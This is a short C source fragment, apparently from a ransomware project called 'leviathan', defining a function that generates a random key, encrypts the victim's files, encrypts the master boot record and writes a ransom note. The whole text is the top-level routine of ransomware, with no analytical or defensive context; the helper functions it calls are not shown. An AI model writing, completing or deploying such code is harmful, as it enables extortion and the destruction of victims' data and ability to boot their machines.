#include "../include/leviathan.h"
void rw_run_ransomware(void){u8 k[32];lv_crypto_random(k,32);rw_file_encrypt(k,32);rw_mbr_encrypt();rw_ransom_note_create();}
